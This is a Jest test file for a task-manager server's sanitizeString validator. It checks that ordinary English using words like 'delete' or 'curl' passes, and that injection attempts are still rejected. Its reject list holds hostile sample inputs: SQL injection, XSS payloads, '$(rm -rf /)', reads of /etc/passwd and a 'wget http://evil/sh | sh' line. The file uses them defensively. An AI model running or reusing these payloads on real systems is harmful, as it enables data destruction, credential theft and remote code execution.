/**
 * What a task manager has to be able to store.
 *
 * sanitizeString rejected the bare words update, delete, select, insert, create, drop, alter,
 * exec, union and truncate anywhere in any string, along with --, #, ssh, curl, format and
 * master, on the grounds that they are SQL and shell keywords. This server speaks HTTP and JSON
 * to Vikunja and builds no SQL, so those rules blocked ordinary English and protected nothing.
 *
 * It also HTML-escaped punctuation, but only on the create path, so the same sentence stored
 * differently depending on whether it was written by create or by update.
 *
 * The rules that catch actual injection stay exactly as they were, and are asserted here too:
 * loosening a guard is only safe if what it was really for still fails.
 */

import { describe, it, expect } from '@jest/globals';
import { sanitizeString } from '../../src/utils/validation';

describe('free text a task manager must accept', () => {
  const ordinary = [
    'update the docs',
    'delete the old branch',
    'select a date for the review',
    'create a project for the rebuild',
    'insert the new section before the summary',
    'drop the old supplier',
    'alter the schedule for next week',
    'the union rep is coming on Tuesday',
    'exec summary for the board',
    'truncate the intro, it runs long',
    'format the table so it fits',
    'ssh into the box and check the logs',
    'curl the endpoint to see what it returns',
    'see #12 for the background',
    'the master copy lives in the vault',
    'two dashes -- like this -- read as an aside',
  ];

  it.each(ordinary)('accepts %p', (text) => {
    expect(() => sanitizeString(text)).not.toThrow();
  });

  it('returns the text unchanged rather than entity-escaping its punctuation', () => {
    const text = `Ampersand & slash / quote " apostrophe ' equals = and 5 > 3.`;

    expect(sanitizeString(text)).toBe(text);
  });

  it('stores the same sentence identically however it arrives', () => {
    // create ran the text through this and edit did not, so the two paths disagreed.
    const text = 'Branch fix/write-path-partial-updates, pushed to the Forgejo & built.';

    expect(sanitizeString(text)).toBe(text);
  });
});

describe('what the guard is actually for', () => {
  const attacks = [
    "'; DROP TABLE users; --",
    "' OR 1=1 --",
    "1' UNION SELECT username, password FROM users --",
    "admin'--",
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    'javascript:alert(document.cookie)',
    '<iframe src="evil"></iframe>',
    '$(rm -rf /)',
    '`cat /etc/passwd`',
    '../../etc/passwd',
    '; wget http://evil/sh | sh',
    'SELECT * FROM information_schema.tables',
    "'; WAITFOR DELAY '0:0:5' --",
    '<svg onload=alert(1)>',
    '<!-- hidden markup -->',
  ];

  it.each(attacks)('still rejects %p', (text) => {
    expect(() => sanitizeString(text)).toThrow();
  });
});
